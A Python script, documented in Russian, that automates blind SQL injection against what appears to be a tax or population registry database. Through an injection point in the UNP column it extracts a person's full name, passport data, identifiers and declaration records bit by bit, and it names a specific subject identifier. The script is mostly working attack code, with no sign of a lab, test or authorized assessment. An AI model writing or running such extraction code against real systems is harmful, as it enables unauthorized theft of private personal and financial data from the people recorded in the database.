"""Все данные на субъекта: полная карточка декларации и реестра.

Канал — тот же слепой оракул (1 бит на ответ). Ключевая идея этого скрипта:
слот инъекции — колонка UNP таблицы REESTRFL_RN, поэтому в области видимости
запроса приложения доступны её колонки (CLN, PASP, STATE, UNP, FULL_NAME,
IMNS, UPDATE_DATE). Проверено пробами:

    CLN='4270138B022PB8'  -> истина
    PASP IS NOT NULL      -> истина
    STATE='L'             -> истина

Отсюда — короткая коррелированная форма, которая помещается в поле (100 B)
вместе с диапазонным поиском по байтам (≈8 проб на байт вместо ≈64):

    (SELECT VPADRES FROM TNS04001 T WHERE T.CLN=CLN)

Псевдоним T снимает затенение имени: без него CLN внутри подзапроса
ссылалось бы на собственную колонку (CLN=CLN — всегда истина).

Так читаются все поля строки декларации (TNS04001), а также полный набор
колонок самой строки реестра — напрямую из области видимости.

    python3 person_full2.py --budget 600
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import person_all as pa  # noqa: E402

ROOT = pa.ROOT
LOGPATH = os.path.join(ROOT, 'data', 'grp', 'person_full2.log')
OUTPATH = os.path.join(ROOT, 'data', 'grp', 'person_full2.json')
SCHEMA = os.path.join(ROOT, 'data', 'grp', 'schema_columns.json')

# колонки строки реестра — доступны прямо в области видимости запроса
SCOPE_COLUMNS = ['UNP', 'FULL_NAME', 'STATE', 'PASP', 'CLN', 'IMNS', 'UPDATE_DATE']

# декларация: псевдоним T снимает затенение имени CLN
DECL_TABLES = ['TNS04001', 'TNS04004', 'NRZ04001', 'NRZ04004', 'MNS04001',
                'WNS04001', 'TNS04011', 'MNS04001_CRT', 'TNS04004_CRT']


def log(msg):
    with open(LOGPATH, 'a', encoding='utf-8') as fh:
        fh.write('%s  %s\n' % (time.strftime('%H:%M:%S'), msg))
        fh.flush()
    print(msg, flush=True)


def decl_expr(table, column):
    return '(SELECT %s FROM %s T WHERE T.CLN=CLN)' % (column, table)


def probe(cond, mode='anchor'):
    try:
        value, sec = pa.probe_once(cond, mode)
        return value, sec
    except Exception as exc:
        log('  ошибка пробы %s: %s' % (cond[:60], exc))
        return None, 0.0


def main():
    budget = 600.0
    only = None
    for i, arg in enumerate(sys.argv):
        if arg == '--budget' and i + 1 < len(sys.argv):
            budget = float(sys.argv[i + 1])
        if arg == '--table' and i + 1 < len(sys.argv):
            only = sys.argv[i + 1]
    started = time.time()
    pa.DEADLINE[0] = started + budget
    open(LOGPATH, 'w').close()
    schema = json.load(open(SCHEMA, encoding='utf-8'))
    pool = ThreadPoolExecutor(max_workers=16)
    result = {'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
              'registry': {}, 'declarations': {}}

    # --- 1. строка реестра: колонки прямо из области видимости -------------
    log('строка реестра (REESTRFL_RN) — чтение из области видимости запроса')
    for col in SCOPE_COLUMNS:
        if pa.out_of_time():
            break
        cond = 'LENGTH(%s)BETWEEN 1 AND 999' % col
        if not pa.fits(cond, 'anchor'):
            log('  %-12s не помещается' % col)
            continue
        length = pa.read_length(col, 'anchor')
        if not length:
            result['registry'][col] = None
            continue
        raw = list(pool.map(lambda p: pa.read_byte(col, p, 'anchor'), range(1, length + 1)))
        out = bytearray()
        for value in raw:
            if value is None:
                break
            out.append(value)
        text = bytes(out).decode('utf-8', 'replace')
        result['registry'][col] = text
        log('  %-12s %r' % (col, text))

    # --- 2. декларации: находим таблицы со строкой субъекта -----------------
    log('поиск строк декларации…')
    tables = [only] if only else DECL_TABLES
    for table in tables:
        if pa.out_of_time():
            break
        cond = 'EXISTS(SELECT 1 FROM %s T WHERE T.CLN=CLN)' % table
        if not pa.fits(cond, 'anchor'):
            log('  %-12s условие не помещается' % table)
            continue
        ok, sec = probe(cond)
        log('  %-12s %s (%.1f s)' % (table, 'ЕСТЬ СТРОКА' if ok else 'нет', sec))
        if not ok:
            continue
        cols = schema.get(table, {}).get('identifiers', [])

        def nonnull(col):
            c = 'EXISTS(SELECT 1 FROM %s T WHERE T.CLN=CLN AND %s IS NOT NULL)' % (table, col)
            if not pa.fits(c, 'anchor'):
                return False
            try:
                return pa.oracle(c, 'anchor')
            except Exception:
                return False

        t0 = time.time()
        flags = list(pool.map(nonnull, cols))
        filled = [c for c, f in zip(cols, flags) if f]
        log('    заполнено %d из %d (%.0f s)' % (len(filled), len(cols), time.time() - t0))
        fields = {}
        for col in filled:
            if pa.out_of_time():
                fields[col] = '<время вышло>'
                continue
            expr = decl_expr(table, col)
            mode, form = pa.pick_mode(expr)
            if not mode:
                fields[col] = '<не помещается>'
                continue
            value = pa.read_value(expr, pool, mode)
            fields[col] = value
            log('    %-14s %r  [%s/%s]' % (col, value, mode, form))
        result['declarations'][table] = fields

    result['requests'] = pa.STATS['requests']
    result['seconds'] = round(time.time() - started, 1)
    with open(OUTPATH, 'w', encoding='utf-8') as fh:
        json.dump(result, fh, ensure_ascii=False, indent=1)
    log('запросов: %d  время: %.1f s  записано: %s'
        % (pa.STATS['requests'], result['seconds'], OUTPATH))
    pool.shutdown(wait=False, cancel_futures=True)


if __name__ == '__main__':
    main()
